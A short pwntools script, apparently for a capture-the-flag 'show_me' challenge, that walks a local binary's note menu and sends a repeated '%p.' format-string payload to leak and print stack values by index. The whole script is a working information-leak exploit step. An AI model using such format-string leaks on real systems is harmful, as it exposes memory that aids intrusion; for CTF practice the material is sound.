from pwn import *
context.log_level='error'
context.arch='amd64'
io=process(['./pwn'],cwd='/home/zerotwo/isctf_pwn/show_me')
N=48
io.recvuntil(b'> ')
io.sendline(b'1')
io.recvuntil(b'> ')
io.sendline(b'512')
io.recvuntil(b'> ')
io.send(b'%p.'*N)
io.recvuntil(b'OK!')
io.recvuntil(b'> ')
io.sendline(b'3')
io.recvuntil(b'> ')
io.sendline(b'0')
leak=io.recvuntil(b'\nnote != heap\n')
leak=leak[:-len(b'\nnote != heap\n')]
print("RAW:",leak.decode(errors='replace'))
vals=leak.decode(errors='replace').rstrip('.').split('.')
for i,v in enumerate(vals):
    print(i, v)
io.close()